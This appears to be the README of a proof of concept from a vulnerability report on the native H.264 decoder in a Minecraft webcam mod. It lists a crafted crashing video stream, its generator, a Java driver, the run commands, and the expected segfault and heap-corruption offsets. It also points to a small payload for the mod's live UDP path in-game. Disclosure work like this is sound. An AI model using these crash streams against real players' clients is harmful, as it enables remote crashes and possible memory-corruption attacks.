# Standalone PoC (shipped jar, any JVM)

Files:
- `svc25.264` — 2,721-byte crashing Annex-B stream (sha256 `d024a689eaf10b644024a0434570143ea1ec8e600d65ef794420bd6c43948be5`)
- `t2.264` — 2,685-byte 256×64 baseline stream that decodes cleanly
- `mkpoc25.py`, `bits.py` — generator: `python mkpoc25.py` rewrites `svc25.264` byte-for-byte
- `Poc2.java` — drives the jar's public `H264Decoder` API (`decodeRGBA` twice, then `close()`)

Run against the untouched `webcam-fabric-4.4.1-1.21.11.jar` (copy it as `orig.jar` next to these files):

```bash
javac -cp orig.jar Poc2.java
java -cp orig.jar:. Poc2 t2.264      # decode -> 256x64 ts=0 len=65536 (exit 0)
java -cp orig.jar:. Poc2 svc25.264   # SIGSEGV in libjavah264.so / javah264.dll (exit 134 on Linux)
```

Expected result on `linux-x64`: `SIGSEGV (0xb)` in `libjavah264.so+0xd5e10` (or `+0xdade8`), exit 134.
On `windows-x64` the decoder may return `null` twice and then fault in `destroyDecoder0` (`javah264.dll+0x59f10`) when `close()` frees the corrupted heap.

The 2,721-byte stream is too large for the mod's live UDP path (Netty receive buffer 2048 B); use `../live/payloads/var_256_4095.264` (130 B) for the in-game PoC.
